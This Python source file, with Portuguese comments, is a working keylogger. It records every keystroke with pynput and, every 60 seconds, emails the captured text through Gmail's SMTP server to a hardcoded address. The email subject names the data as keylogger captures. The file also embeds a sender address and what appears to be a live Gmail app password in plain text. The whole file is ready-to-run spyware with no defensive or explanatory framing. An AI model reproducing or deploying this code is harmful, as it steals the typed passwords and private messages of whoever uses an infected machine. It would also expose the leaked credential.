from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log =""

#Configuração de E-mail
EMAIL_ORIGEM = "demoreceberdados@gmail.com"
EMAIL_DESTINO = "nicolasclaytonparpinelli@gmail.com"
SENHA = "kojr efru cybm znuj"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar e-mail:", e)

        log = ""

    #Agendar o envio do próximo e-mail em 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass #Ignorar control 

#Iniciar o envio de e-mails

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()